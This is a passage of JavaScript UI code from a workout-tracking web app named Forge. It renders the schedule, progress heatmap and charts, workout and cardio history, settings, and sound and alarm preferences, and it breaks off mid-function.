function renderCardioCard(prescriptions, level) {
  return `
<div class="mt24" style="margin-top:24px">
  <div class="sec-head">Cardio prescription</div>
  <div style="display:flex;flex-direction:column;gap:12px">
    ${prescriptions.map(p => `
      <div class="card">
        <div style="display:flex;align-items:center;justify-content:space-between;margin-bottom:12px">
          <div class="display" style="font-size:20px">${p.type || p.label}</div>
          <span class="tag t-green">${p.frequency || ''}</span>
        </div>
        <div class="dim fs13 mb16" style="margin-bottom:12px">${p.desc}</div>
        <div style="display:flex;gap:20px;flex-wrap:wrap">
          <div><div class="label">Duration</div><div class="mono fs12 mt8" style="margin-top:4px;color:var(--forge-green)">${p.duration}</div></div>
          <div><div class="label">Zone</div><div class="mono fs12 mt8" style="margin-top:4px">${p.zone}</div></div>
          <div><div class="label">HR range</div><div class="mono fs12 mt8" style="margin-top:4px">${p.hrRange}</div></div>
        </div>
      </div>
    `).join('')}
  </div>
</div>`;
}

// ── SCHEDULE ──
export function renderSchedule() {
  const { profile, program, currentPhase } = state;
  if (!profile || !program) return '<p class="dim">No program found.</p>';

  const today    = new Date();
  const todayName = ['Sunday','Monday','Tuesday','Wednesday','Thursday','Friday','Saturday'][today.getDay()];
  const phData   = program.phaseWorkouts?.[phaseKey(currentPhase)];

  return `
<div class="page-header">
  <div class="label" style="margin-bottom:6px">Weekly overview</div>
  <h1 class="display page-title">Schedule</h1>
  <div class="page-sub">Phase ${currentPhase}: ${PHASE_NAMES[currentPhase-1]}</div>
</div>
<button class="btn btn-secondary" style="margin-bottom:20px" onclick="daysSheet()">Change days</button>

<div class="label">Phase</div>
<div class="sel-row" role="group" aria-label="Phase" style="margin-bottom:28px">
  ${PHASE_NAMES.map((n,i) => `
    <button class="wtab ${i+1===currentPhase?'active':''}" onclick="changePhase(${i+1})" aria-pressed="${i+1===currentPhase}">${i+1}. ${n}</button>
  `).join('')}
</div>

<div class="g-auto">
  ${(program.splitDays || []).map(s => {
    const isToday = s.day === todayName;
    const workout = phData?.[s.day];
    return `
    <div class="day-card ${isToday ? 'today-card' : ''}">
      <div class="day-head">
        <div>
          <div class="day-name" >${s.day}</div>
          ${isToday ? '<div style="font-size:12px;font-family:var(--ff-mono);color:var(--fire);">Today</div>' : ''}
        </div>
        <span class="day-type">${s.type[0].toUpperCase() + s.type.slice(1)}</span>
      </div>
      <div class="day-body">
        <div style="font-weight:500;font-size:15px;margin-bottom:6px">${s.label}</div>
        ${workout?.exercises?.length ? `
          ${fitToday(workout.exercises, { plan: true }).list.slice(0,4).map(ex => `
            <div style="display:flex;justify-content:space-between;font-size:13px;padding:5px 0;border-bottom:1px solid var(--border);color:var(--text-2)">
              <span>${ex.name}</span>
              <span class="mono muted" style="font-size:12px">${ex.sets}×${ex.reps}</span>
            </div>
          `).join('')}
          ${workout.exercises.length > 4 ? `<div class="muted mt8" style="font-size:13px;font-family:var(--ff-mono);margin-top:6px">+${workout.exercises.length-4} more</div>` : ''}
        ` : `<div class="muted fs12">${s.type === 'rest' ? 'Rest & mobility' : 'See cardio prescription'}</div>`}
      </div>
    </div>`;
  }).join('')}
</div>
`;
}

// ── PROGRESS ──
// ── Training consistency heatmap (GitHub-style, last 16 weeks) ──
// Counts any logged training day: workouts (incl. sessions), cardio, activity,
// and HIIT logs. Keyed by LOCAL calendar day, like the log pages and streak —
// a UTC key put an evening session in Los Angeles on tomorrow's square.
function _activeDayCounts() {
  const counts = {};
  const add = (d) => {
    if (!d) return;
    let key = String(d).slice(0, 10);
    if (!/^\d{4}-\d{2}-\d{2}$/.test(key)) {
      const t = new Date(d);
      if (isNaN(t)) return;
      key = localDateStr(t);
    }
    counts[key] = (counts[key] || 0) + 1;
  };
  (state.workoutLog  || []).forEach(e => add(e.date));
  (state.cardioLog   || []).forEach(e => add(e.date));
  (state.activityLog || []).forEach(e => add(e.date));
  (state.hiitState?.logs || []).forEach(e => add(e.date));
  return counts;
}

function _heatmapHTML() {
  const counts   = _activeDayCounts();
  const todayKey = localDateStr();
  const today    = new Date(); today.setHours(12, 0, 0, 0);
  const dow      = today.getDay();                     // 0 = Sun
  const weeks    = 16;

  let cells = '';
  let activeDays = 0;
  for (let i = 0; i < weeks * 7; i++) {
    // Calendar steps, not 24h steps: across a DST change those drift a day.
    const d   = new Date(today); d.setDate(today.getDate() - (7 * (weeks - 1) + dow) + i);
    const key = localDateStr(d);
    const n   = counts[key] || 0;
    const future = key > todayKey;
    if (n > 0 && !future) activeDays++;
    const lvl = n >= 3 ? 'l3' : n === 2 ? 'l2' : n === 1 ? 'l1' : '';
    cells += `<span class="hm-cell ${lvl}${future ? ' future' : ''}${key === todayKey ? ' today' : ''}" title="${key}${n ? ` · ${n} ${n === 1 ? 'entry' : 'entries'}` : ''}"></span>`;
  }

  return `
<div class="sec-head" style="margin-bottom:12px">Training consistency</div>
<div class="card mb24" style="margin-bottom:24px">
  <div class="dim fs12" style="margin-bottom:12px">${activeDays} active day${activeDays === 1 ? '' : 's'} in the last ${weeks} weeks</div>
  <div class="hm-wrap">
    <div class="hm-flex">
      <div class="hm-dows"><span></span><span>M</span><span></span><span>W</span><span></span><span>F</span><span></span></div>
      <div class="hm-grid">${cells}</div>
    </div>
  </div>
  <div class="hm-legend">Less <span class="hm-cell"></span><span class="hm-cell l1"></span><span class="hm-cell l2"></span><span class="hm-cell l3"></span> More</div>
</div>`;
}

export function renderProgress() {
  const { profile, program, sessions, prs } = state;
  if (!profile || !program) return '<p class="dim">No program found.</p>';

  const prKeys = Object.keys(prs);
  // Nothing logged yet: one clear next step, not an empty heatmap and a chart
  // of zeros.
  const hasAny = (sessions || []).length || (state.workoutLog || []).length || (state.cardioLog || []).length;

  setTimeout(() => {
    if (hasAny) initWeeklyFrequencyChart('weekly-freq-chart', sessions);
    if (sessions.length >= 2) {
      initVolumeChart('volume-chart', sessions);
      initMuscleFrequencyChart('muscle-freq-chart', sessions);
    }
    if (prKeys.length > 0) initStrengthChart('strength-chart-1', sessions, prKeys[0]);
  }, 0);

  return `
<div class="page-header">
  <div class="label" style="margin-bottom:6px">Benchmarks</div>
  <h1 class="display page-title">Progress</h1>
  <div class="page-sub">Strength targets relative to bodyweight · ${levelLabel(profile.level)}</div>
</div>

${hasAny ? `${_heatmapHTML()}

<div class="sec-head" style="margin-bottom:12px">Weekly frequency</div>
<div class="card mb24" style="margin-bottom:24px">
  <div class="chart-wrap" style="height:160px"><canvas id="weekly-freq-chart"></canvas></div>
</div>` : `<div class="card empty-next mb24" style="margin-bottom:24px">
  <div class="label">Nothing logged yet</div>
  <p class="fs13">Log one workout and this page starts filling in: the days you train, how often each week, your strength trends and your personal records.</p>
  <button class="btn btn-fire" onclick="navigate('workout')">Go to today's workout</button>
</div>`}

${sessions.length >= 2 ? `
<div class="sec-head" style="margin-bottom:12px">Muscle groups trained</div>
<div class="card mb24" style="margin-bottom:24px">
  <div class="chart-wrap" style="height:220px"><canvas id="muscle-freq-chart"></canvas></div>
</div>
` : ''}

<div class="g4 mb24" style="margin-bottom:24px">
  <div class="stat s-fire"><div class="label">Goals</div><div class="display stat-word">${goalNames(profile)}</div></div>
  <div class="stat s-green"><div class="label">Level</div><div class="display stat-word">${levelLabel(profile.level)}</div></div>
  <div class="stat s-steel"><div class="label">Equipment</div><div class="display stat-word">${equipLabel(profile.equipment) || 'Not set'}</div></div>
  <div class="stat s-ember"><div class="label">PRs</div><div class="display stat-word">${prKeys.length}</div></div>
</div>

${sessions.length >= 2 ? `
<div class="sec-head" style="margin-bottom:12px">Session volume</div>
<div class="card mb24" style="margin-bottom:24px">
  <div class="chart-wrap" style="height:180px"><canvas id="volume-chart"></canvas></div>
</div>
` : ''}

${prKeys.length > 0 ? `
<div class="sec-head" style="margin-bottom:12px">Strength trend — ${EXERCISES[prKeys[0]]?.name || prKeys[0].replace(/_/g,' ')} · PR ${formatWeight(state.prs[prKeys[0]]?.weight)}</div>
<div class="card mb24" style="margin-bottom:24px">
  <div class="chart-wrap" style="height:180px" id="strength-chart-1-wrap"><canvas id="strength-chart-1"></canvas></div>
</div>
` : ''}

<div class="sec-head">Strength benchmarks</div>
<div class="card mb24" style="margin-bottom:24px;overflow-x:auto">
  <div style="min-width:500px">
    <div style="display:grid;grid-template-columns:1fr 90px 90px 90px 90px 110px;gap:12px;padding:0 0 10px;border-bottom:1px solid var(--border);margin-bottom:4px">
      <div class="label">Lift</div>
      <div class="label tc">Wk 1</div>
      <div class="label tc">Wk 4</div>
      <div class="label tc">Wk 8</div>
      <div class="label tc">Wk 12</div>
      <div class="label tc" style="color:var(--fire)">Goal</div>
    </div>
    ${(program.benchmarks || []).map(b => `
      <div style="display:grid;grid-template-columns:1fr 90px 90px 90px 90px 110px;gap:12px;padding:12px 0;border-bottom:1px solid var(--border);font-size:14px;align-items:center">
        <div style="font-weight:500">${b.lift}</div>
        <div class="mono muted tc fs11">${b.w1}</div>
        <div class="mono muted tc fs11">${b.w4}</div>
        <div class="mono muted tc fs11">${b.w8}</div>
        <div class="mono muted tc fs11">${b.w12}</div>
        <div class="mono fire tc fs12" style="font-weight:600">${b.goal}</div>
      </div>
    `).join('')}
  </div>
</div>

${program.cardioPrescriptions?.length ? `
  <div class="sec-head">Cardio prescription</div>
  <div class="g-auto mb24" style="margin-bottom:24px">
    ${(program.cardioPrescriptions || []).map(p => `
      <div class="card">
        <div class="label" style="margin-bottom:8px">${p.label || p.type}</div>
        <div class="display" style="font-size:22px;margin-bottom:8px">${(p.type||'')}</div>
        <div class="dim fs12" style="margin-bottom:12px">${p.desc}</div>
        <div style="display:flex;gap:16px">
          <div><div class="label">Duration</div><div class="mono fs12 mt8" style="margin-top:4px;color:var(--forge-green)">${p.duration}</div></div>
          <div><div class="label">Zone</div><div class="mono fs12 mt8" style="margin-top:4px">${p.zone}</div></div>
        </div>
      </div>
    `).join('')}
  </div>
` : ''}

<div class="sec-head">Program targets</div>
<div class="card">
  <div style="display:flex;flex-direction:column;gap:12px">
    ${(program.targets || []).map(t => `
      <div style="display:flex;gap:12px;align-items:flex-start">
        <span style="color:var(--fire);margin-top:3px;font-size:13px">◆</span>
        <span class="fs13">${t}</span>
      </div>
    `).join('')}
  </div>
</div>
`;
}

// ── WORKOUT HISTORY · CARDIO ──
// These were one page called "Log" under a tab called "Cardio", which opened
// on strength sessions.
let _histN = 40;
window.historyMore = () => { const y = window.scrollY; _histN += 50; window.refreshCurrentPage?.(); window.scrollTo({ top: y, behavior: 'instant' }); };
window.historyClear = async () => { const n = state.workoutLog.length; if (await sure(`Delete all ${n} workout${n === 1 ? '' : 's'} from your history? This cannot be undone.`)) window.clearWorkoutLog(); };
export function renderHistory() {
  const { workoutLog } = state;
  return `
${pageHeader('Workouts', { sub: workoutLog.length ? `${workoutLog.length} logged, newest first` : 'Every session you finish is kept here' })}
<button class="btn btn-secondary w100" style="margin-bottom:16px" onclick="pastWorkout()">Log a workout you already did</button>
${renderSessionsTab(workoutLog)}`;
}
export function renderCardio() {
  const n = state.cardioLog.length;
  return `
${pageHeader('Cardio', { sub: n ? `${n} session${n === 1 ? '' : 's'} logged` : 'Runs, rides, swims and rows' })}
<div id="cardio-section">${renderCardioLog()}</div>`;
}

function renderSessionsTab(workoutLog) {
  if (!workoutLog.length) return `
<div class="card tc" style="padding:64px 24px">
  <div style="font-size:48px;margin-bottom:16px">📋</div>
  <div class="display" style="font-size:28px;margin-bottom:8px">No sessions yet</div>
  <div class="dim" style="margin-bottom:24px">Complete your first workout to start tracking</div>
  <button class="btn btn-fire" onclick="navigate('workout')">Go to Workout →</button>
</div>`;

  return `
<div class="card list-card">
  ${workoutLog.slice(0, _histN).map((l) => logRowHTML(l, true)).join('')}
</div>
${workoutLog.length > _histN ? `<button class="btn btn-secondary w100" style="margin-top:12px" onclick="historyMore()">Show ${Math.min(50, workoutLog.length - _histN)} more</button>` : ''}
<button class="quiet-danger" onclick="historyClear()">Clear workout history</button>`;
}

// ── SETTINGS ──
// Goals change the calorie target at once. Workouts are only rebuilt when asked,
// because that swaps the exercises in them.
function _goalsHTML(profile) {
  const goals = goalsOf(profile), built = goalsOf(state.program?.profile);
  const stale = state.program?.profile && state.program.splitDays?.length && built.join() !== goals.join();
  // Plans made before v3.52 could hold an empty day, or lifts for kit the person
  // does not have. They keep their plan, but are offered a working one.
  const owned = toItemSet(profile.equipment || 'full_gym');
  const broken = Object.values(state.program?.phaseWorkouts || {}).some((ph) => Object.values(ph || {}).some((d) => Array.isArray(d?.exercises) && (!d.exercises.length || d.exercises.some((e) => EXERCISES[e?.id] && !exerciseAvailable(EXERCISES[e.id], owned, e.id)))));
  const why = stale ? `Your workouts still follow: ${goalNames(state.program.profile).toLowerCase()}.` : 'Some of your workouts are empty or need equipment you do not have.';
  return `
<div class="goal-edit" id="goal-edit">
  <div class="label" id="goal-edit-l">Goals (pick any)</div>
  <div class="seg" role="group" aria-labelledby="goal-edit-l">${GOAL_OPTIONS.map((o) => `<button class="seg-btn ${goals.includes(o.id) ? 'active' : ''}" data-goal="${o.id}" aria-pressed="${goals.includes(o.id)}" onclick="toggleGoal('${o.id}')">${o.label}</button>`).join('')}</div>
  <p class="goal-note">${goalNotes(goals, profile.level, profile).join('; ').replace(/^./, (c) => c.toUpperCase())}.</p>
  ${stale || broken ? `<div class="goal-stale"><p>${why} Updating them picks new exercises. Your schedule, week and history stay.</p><button class="btn btn-secondary" onclick="rebuildForGoals()">Update my workouts</button></div>` : ''}
</div>`;
}
export function renderSettings() {
  const { profile } = state;

  return `
<div class="page-header">
  <div class="label" style="margin-bottom:6px">Account</div>
  <h1 class="display page-title">Settings</h1>
  <div class="page-sub">Manage your program, profile &amp; data</div>
</div>

${(() => {
  // Install-to-phone card. Hidden once running as an installed app.
  if (typeof window !== 'undefined' && window.isStandalone && window.isStandalone()) return '';
  const canPrompt = typeof window !== 'undefined' && window.canInstallApp && window.canInstallApp();
  const ios = typeof window !== 'undefined' && window.isIOS && window.isIOS();
  const body = canPrompt
    ? `<button class="btn btn-fire" onclick="installApp()">📲 Install App</button>
       <div class="muted fs12 mt-2">Adds Forge to your home screen — full-screen, works offline.</div>`
    : ios
      ? `<div class="fs13">Tap the <strong>Share</strong> icon in Safari, then <strong>“Add to Home Screen.”</strong></div>
         <div class="muted fs12 mt-2">Forge opens full-screen from your home screen and works offline.</div>`
      : `<div class="fs13">In your browser menu, choose <strong>“Install app”</strong> or <strong>“Add to Home Screen.”</strong></div>
         <div class="muted fs12 mt-2">Forge opens full-screen from your home screen and works offline.</div>`;
  return `
<div class="card mb24" style="margin-bottom:24px">
  <div class="sec-head" style="margin-bottom:16px">Install on your phone</div>
  ${body}
</div>`;
})()}

<div class="g2 mb24" style="margin-bottom:24px">
  <div class="card">
    <div class="sec-head" style="margin-bottom:16px">Your profile</div>
    ${profile ? `
      ${_goalsHTML(profile)}
      <div style="display:flex;flex-direction:column;gap:10px">
        ${[
          ['Name',       displayName()],
          ['Level',      levelLabel(profile.level)],
          ['Equipment',  equipLabel(profile.equipment) || '—'],
          ['Training days', `${profile.daysPerWeek} a week <button class="sec-link" onclick="daysSheet()">Change</button>`],
          ['Bodyweight', profile.weight ? formatWeight(profile.weight) : 'Not set'],
          ['BMR',        profile.bmr  ? `${profile.bmr} kcal/day` : 'Not set'],
          ['TDEE',       profile.tdee ? `${profile.tdee} kcal/day` : 'Not set'],
        ].map(([k,v]) => `
          <div style="display:flex;justify-content:space-between;font-size:14px;padding:8px 0;border-bottom:1px solid var(--border)">
            <span class="muted">${k}</span>
            <span style="font-weight:500">${v}</span>
          </div>
        `).join('')}
      </div>
    ` : '<div class="dim fs13">No profile set</div>'}
  </div>

  <div class="card">
    <div class="sec-head" style="margin-bottom:16px">Actions</div>
    <div style="display:flex;flex-direction:column;gap:10px">
      <button class="btn btn-ghost w100" onclick="navigate('equipment')">🎒 Edit Equipment / Gym Profiles</button>
      <button class="btn btn-ghost w100" onclick="navigate('onboard')">↺ Redo Quiz (New Program)</button>
      <button class="btn btn-ghost w100" onclick="navigate('builder')">✏ Manual Builder</button>
      <button class="btn btn-danger w100" onclick="resetAsk()">Reset all data</button>
    </div>
  </div>
</div>

<!-- YOUR DATA -->
${keepCardHTML()}
<div class="card mb24" style="margin-bottom:24px">
  <div class="sec-head" style="margin-bottom:10px">Import and export</div>
  <button class="btn btn-secondary w100" onclick="openImportDialog()">Import from other apps</button>
  <div class="muted fs12" style="margin-top:8px">Apple Health, Strava, Garmin, Strong, Hevy, FitNotes</div>

  <div style="margin-top:20px">
    <div class="label" style="margin-bottom:10px">Export CSV</div>
    <div style="display:flex;gap:8px;flex-wrap:wrap">
      <button class="btn btn-ghost btn-sm" onclick="exportCSV('food')">📊 Food Log</button>
      <button class="btn btn-ghost btn-sm" onclick="exportCSV('sleep')">📊 Sleep Log</button>
      <button class="btn btn-ghost btn-sm" onclick="exportCSV('activity')">📊 Activity Log</button>
      <button class="btn btn-ghost btn-sm" onclick="exportCSV('body')">📊 Body Log</button>
      <button class="btn btn-ghost btn-sm" onclick="exportCSV('metrics')">📊 Custom Metrics</button>
    </div>
  </div>
</div>

<!-- APPEARANCE / THEMES -->
<div class="card mb24" style="margin-bottom:24px">
  <div class="sec-head" style="margin-bottom:16px">Theme</div>
  ${THEMES.map(([kind, list, scene]) => `<h3 class="theme-kind">${kind}</h3><div class="theme-picker">${list.map((t) => themeTile(t, scene)).join('')}</div>`).join('')}
</div>

<!-- WORKOUT SETTINGS -->
<div class="card mb24" style="margin-bottom:24px">
  <div class="sec-head" style="margin-bottom:16px">Workout settings</div>
  <div style="display:flex;justify-content:space-between;align-items:center;padding:12px 0;border-bottom:1px solid var(--border)">
    <div>
      <div style="font-size:14px;font-weight:500">Default Rest Time</div>
      <div class="muted fs11" style="margin-top:2px">Auto-starts after each logged set</div>
    </div>
    <select class="form-input" aria-label="Default rest time" style="width:120px" onchange="saveRestSetting(this.value)">
      ${[['60','60 sec'],['90','90 sec'],['120','2 min'],['180','3 min'],['300','5 min']].map(([v,l]) =>
        `<option value="${v}" ${(state.settings?.restSeconds ?? 90) == v ? 'selected' : ''}>${l}</option>`
      ).join('')}
    </select>
  </div>
  <div style="display:flex;justify-content:space-between;align-items:center;padding:12px 0;border-bottom:1px solid var(--border)">
    <div>
      <div style="font-size:14px;font-weight:500">Progression Scheme</div>
      <div class="muted fs11" style="margin-top:2px">How the app suggests your next weight</div>
    </div>
    <select class="form-input" aria-label="Progression scheme" style="width:150px" onchange="setProgression(this.value)">
      ${[['double','Double progression'],['linear','Linear (add each time)'],['greyskull','Greyskull LP'],['none','None: repeat last time']].map(([v,l]) =>
        `<option value="${v}" ${(state.settings?.progression || 'double') === v ? 'selected' : ''}>${l}</option>`
      ).join('')}
    </select>
  </div>
  <div style="display:flex;justify-content:space-between;align-items:center;padding:12px 0;border-bottom:1px solid var(--border)">
    <div>
      <div style="font-size:14px;font-weight:500">Weight Units</div>
      <div class="muted fs11" style="margin-top:2px">How weights are shown across the app</div>
    </div>
    <select class="form-input" aria-label="Weight unit" style="width:120px" onchange="setWeightUnit(this.value)">
      ${[['lbs','Pounds (lbs)'],['kg','Kilograms (kg)']].map(([v,l]) =>
        `<option value="${v}" ${(state.settings?.weightUnit || 'lbs') === v ? 'selected' : ''}>${l}</option>`
      ).join('')}
    </select>
  </div>
  <div style="display:flex;justify-content:space-between;align-items:center;padding:12px 0;border-bottom:1px solid var(--border)">
    <div>
      <div style="font-size:14px;font-weight:500">Distance Units</div>
      <div class="muted fs11" style="margin-top:2px">Cardio and activity distances and pace</div>
    </div>
    <select class="form-input" aria-label="Distance unit" style="width:120px" onchange="setDistanceUnit(this.value)">
      ${[['miles','Miles (mi)'],['km','Kilometres (km)']].map(([v,l]) =>
        `<option value="${v}" ${(state.settings?.distanceUnit === 'km' ? 'km' : 'miles') === v ? 'selected' : ''}>${l}</option>`
      ).join('')}
    </select>
  </div>
  <div style="display:flex;justify-content:space-between;align-items:center;padding:12px 0;border-bottom:1px solid var(--border)">
    <div>
      <div style="font-size:14px;font-weight:500">Forge Rank</div>
      <div class="muted fs11" style="margin-top:2px">XP, levels, daily quests, badges and celebrations</div>
    </div>
    <button class="seg-btn ${state.settings?.gamify !== false ? 'active' : ''}" onclick="setGamify(${state.settings?.gamify === false})">${state.settings?.gamify !== false ? 'On' : 'Off'}</button>
  </div>
  <div style="display:flex;justify-content:space-between;align-items:center;padding:12px 0;border-bottom:1px solid var(--border)">
    <div>
      <div style="font-size:14px;font-weight:500">Weekly Training Goal</div>
      <div class="muted fs11" style="margin-top:2px">Training days a week that keep your weekly streak alive</div>
    </div>
    <select class="form-input" aria-label="Weekly training goal" style="width:120px" onchange="setWeeklyGoal(this.value)">
      ${[1,2,3,4,5,6,7].map(n => `<option value="${n}" ${weeklyGoal() === n ? 'selected' : ''}>${n} day${n > 1 ? 's' : ''}</option>`).join('')}
    </select>
  </div>
</div>

${_choicesCardHTML()}

${_soundCardHTML()}

<!-- BMR / NUTRITION TARGETS -->
<div class="card mb24" style="margin-bottom:24px">
  <div class="sec-head" style="margin-bottom:16px">Nutrition profile (for calorie targets)</div>
  <div style="display:grid;grid-template-columns:repeat(auto-fill,minmax(160px,1fr));gap:12px;margin-bottom:16px">
    <div>
      <label class="label">Height (ft)</label>
      <input type="number" id="pf-ft" class="form-input" placeholder="5" min="3" max="8" value="${profile?.heightFt || ''}" style="width:100%;margin-top:4px;box-sizing:border-box">
    </div>
    <div>
      <label class="label">Height (in)</label>
      <input type="number" id="pf-in" class="form-input" placeholder="10" min="0" max="11" value="${profile?.heightIn || ''}" style="width:100%;margin-top:4px;box-sizing:border-box">
    </div>
    <div>
      <label class="label">Bodyweight (${weightUnitLabel()})</label>
      <input type="number" id="pf-weight" class="form-input" placeholder="${weightUnitLabel() === 'kg' ? '80' : '180'}" value="${profile?.weight ? toDisplayWeight(profile.weight) : ''}" style="width:100%;margin-top:4px;box-sizing:border-box">
    </div>
    <div>
      <label class="label">Age</label>
      <input type="number" id="pf-age" class="form-input" placeholder="28" min="13" max="100" value="${profile?.age || ''}" style="width:100%;margin-top:4px;box-sizing:border-box">
    </div>
    <div>
      <label class="label">Sex</label>
      <select id="pf-sex" class="form-input" style="width:100%;margin-top:4px">
        <option value="">Select...</option>
        <option value="male"   ${profile?.sex === 'male'   ? 'selected' : ''}>Male</option>
        <option value="female" ${profile?.sex === 'female' ? 'selected' : ''}>Female</option>
      </select>
    </div>
    <div style="grid-column:1/-1">
      <label class="label">Activity level</label>
      <select id="pf-activity" class="form-input" style="width:100%;margin-top:4px">
        <option value="">Select...</option>
        ${Object.entries(ACTIVITY_MULTIPLIERS).map(([id, a]) => `
          <option value="${id}" ${profile?.activityLevel === id ? 'selected' : ''}>${a.label} — ${a.desc}</option>
        `).join('')}
      </select>
    </div>
  </div>
  <button class="btn btn-fire" onclick="saveBMR()">Calculate &amp; Save BMR/TDEE</button>
  ${profile?.tdee ? `<div class="muted fs12" style="margin-top:8px">${profile.bmr ? `Burned at rest: ${profile.bmr.toLocaleString()} kcal. ` : ''}Burned in a day: ${profile.tdee.toLocaleString()} kcal</div>` : ''}
</div>

<div class="alert alert-neutral">
  <span>ℹ️</span>
  <span class="fs13">All data is stored locally in your browser. Nothing is sent to any server.</span>
</div>
`;
}

// ── GLOBAL HANDLERS ──

function _refreshGoals(focusId) {
  const el = document.getElementById('goal-edit');
  if (el) el.outerHTML = _goalsHTML(state.profile);
  if (focusId) document.querySelector(`#goal-edit [data-goal="${focusId}"]`)?.focus({ preventScroll: true });
}
window.toggleGoal = (id) => {
  const cur = goalsOf(state.profile);
  const next = cur.includes(id) ? cur.filter((x) => x !== id) : [...cur, id];
  if (!next.length) { toast('Keep at least one goal.'); return; }
  setGoals(next);
  _refreshGoals(id);
};
window.rebuildForGoals = () => {
  const p = state.program, pr = state.profile, goals = goalsOf(pr);
  const before = { phaseWorkouts: p.phaseWorkouts, targets: p.targets, profile: p.profile };
  p.phaseWorkouts = buildPhaseWorkouts(pr.equipment || 'full_gym', pr.level || 'intermediate', goals, p.splitDays);
  p.targets = buildTargets(goals);
  p.profile = { ...p.profile, goals, goal: goals[0] };
  save(); _refreshGoals();
  toast('Workouts updated for your goals.', { action: { label: 'Undo', fn: () => { Object.assign(state.program, before); save(); _refreshGoals(); } } });
};

window.saveRestSetting = (val) => {
  state.settings.restSeconds = parseInt(val);
  save();
};

window.setProgression = (val) => {
  state.settings.progression = ['double','linear','greyskull','none'].includes(val) ? val : 'double';
  save();
};

// ── SOUND AND ALARMS ──
const _IPHONE = /iP(hone|ad|od)/.test(navigator.userAgent) || (navigator.platform === 'MacIntel' && navigator.maxTouchPoints > 1);
// Warm-ups, and every exercise the person has said more, less or never to.
function _choicesCardHTML() {
  const on = state.settings?.autoWarmup !== false;
  const rows = Object.entries(state.exPrefs || {}).filter(([id]) => EXERCISES[id]).sort((a, b) => a[1].localeCompare(b[1]) || EXERCISES[a[0]].name.localeCompare(EXERCISES[b[0]].name));
  const say = { more: 'More often', less: 'Less often', never: 'Never' };
  return `<div class="card mb24 snd-card" id="choices-card" style="margin-bottom:24px">
  <div class="sec-head">Building your workouts</div>
  <div class="snd-row"><div><div class="snd-name">Add warm-up sets</div><div class="snd-note">Lighter sets before your first heavy lift for each muscle</div></div><button class="switch" role="switch" aria-checked="${on}" aria-label="Add warm-up sets" onclick="setAutoWarmup(${!on})"><i></i></button></div>
  <div class="snd-row"><div><div class="snd-name">Let check-ins change my sets</div><div class="snd-note">After a workout you say how much it was; your plan gets a set more or fewer</div></div><button class="switch" role="switch" aria-checked="${state.settings?.autoSets !== false}" aria-label="Let check-ins change my sets" onclick="setAutoSets(${state.settings?.autoSets === false})"><i></i></button></div>
  <div class="snd-row is-stack"><div><div class="snd-name">Exercise choices</div><div class="snd-note">${rows.length ? 'What you asked to see more, less or never.' : 'Open any exercise and choose More, Less or Never under “Suggest this”.'}</div></div>
  ${rows.map(([id, v]) => `<div class="pref-row"><button class="sec-link" onclick="openExDetail('${id}')">${EXERCISES[id].name}</button><span>${say[v]}</span><button class="btn btn-secondary btn-sm" onclick="choiceReset('${id}')" aria-label="Back to normal: ${EXERCISES[id].name}">Reset</button></div>`).join('')}</div>
</div>`;
}
const _redrawChoices = () => { const el = document.getElementById('choices-card'); if (el) el.outerHTML = _choicesCardHTML(); };
window.setAutoWarmup = (v) => { state.settings.autoWarmup = !!v; save(); cue('select'); _redrawChoices(); };
window.setAutoSets = (v) => { state.settings.autoSets = !!v; save(); cue('select'); _redrawChoices(); };
window.choiceReset = (id) => { setExPref(id, null); _redrawChoices(); };

function _soundCardHTML() {
  const S = state.settings || {}, on = S.sound !== false, buzz = S.haptics !== false;
  const row = (name, note, ctl, stack) => `<div class="snd-row${stack ? ' is-stack' : ''}"><div><div class="snd-name">${name}</div>${note ? `<div class="snd-note">${note}</div>` : ''}</div>${ctl}</div>`;
  const sw = (key, val, label) => `<button class="switch" role="switch" aria-checked="${val}" aria-label="${label}" onclick="setSound('${key}', ${!val})"><i></i></button>`;
  const pick = (key, opts, label) => `<div class="snd-chips" role="group" aria-label="${label}">${opts.map(([v, t]) => `<button class="seg-btn${setting(key) === v ? ' active' : ''}" aria-pressed="${setting(key) === v}" onclick="setSound('${key}', '${v}')">${t}</button>`).join('')}</div>`;
  return `
<div class="card mb24" id="sound-card" style="margin-bottom:24px">
  <div class="sec-head">Sound and alarms</div>
  ${row('Sound', '', sw('sound', on, 'Sound'))}
  ${on ? `
  ${row('Volume', 'On top of your phone’s own volume', `<input type="range" class="snd-range" min="10" max="100" step="5" value="${setting('volume')}" aria-label="Volume" oninput="setVolume(this.value)" onchange="setVolume(this.value, true)">`)}
  ${row('Alarm', 'At the end of a rest or a timer. Tap one to hear it.', pick('alarm', Object.entries(ALARMS).map(([k, a]) => [k, a.name]), 'Alarm sound'), true)}
  ${row('Ring', '', pick('repeat', [['once', 'Once'], ['three', '3 times'], ['until', 'Until I tap']], 'How often the alarm rings'), true)}
  ${row('3-2-1 countdown', 'Three pips before every change', sw('countdown', setting('countdown'), '3-2-1 countdown'))}
  ${row('Say what’s next', 'Your next set after a rest, and work or rest on timers', sw('voice', setting('voice'), 'Say what is next'))}
  ${canRingSilent() ? row('Ring on silent', 'Plays with the silent switch on. It may pause your music.', sw('ringSilent', setting('ringSilent'), 'Ring on silent')) : ''}` : ''}
  ${row('Flash the screen', 'A signal you can see from the bench', sw('flash', setting('flash'), 'Flash the screen'))}
  ${row('Vibration', _IPHONE ? 'iPhones only allow this for websites up to iOS 26.4, so newer ones stay still' : '', sw('haptics', buzz, 'Vibration'))}
  ${buzz && !_IPHONE ? row('Strength', '', pick('hapticLevel', [['normal', 'Normal'], ['strong', 'Strong']], 'Vibration strength')) : ''}
  ${row('Rest alerts', 'A notification when a rest ends and another app is open', `<button class="switch" role="switch" aria-checked="${!!S.restNotify}" aria-label="Rest alerts" onclick="toggleRestNotify()"><i></i></button>`)}
  <p class="snd-foot">${_IPHONE ? 'A locked iPhone pauses every website, so keep the screen on while you rest. A workout or a timer keeps it on for you.' : 'Alarms still ring with another app open. A workout or a timer keeps the screen on for you.'}</p>
</div>`;
}
const _soundRedraw = () => {
  const el = document.getElementById('sound-card');
  if (!el) return;
  const at = document.activeElement?.getAttribute('aria-label'), text = document.activeElement?.textContent;
  el.outerHTML = _soundCardHTML();
  [...document.querySelectorAll('#sound-card button')].find((b) => (at ? b.getAttribute('aria-label') === at : b.textContent === text))?.focus({ preventScroll: true });
};
window.setSound = (key, val) => {
  if (!['sound', 'alarm', 'repeat', 'countdown', 'voice', 'ringSilent', 'flash', 'haptics', 'hapticLevel'].includes(key)) return;
  state.settings[key] = val;
  save(); applyAudioSettings(); hush();
  _soundRedraw();
  // Every choice answers in kind, so nobody has to start a timer to try it.
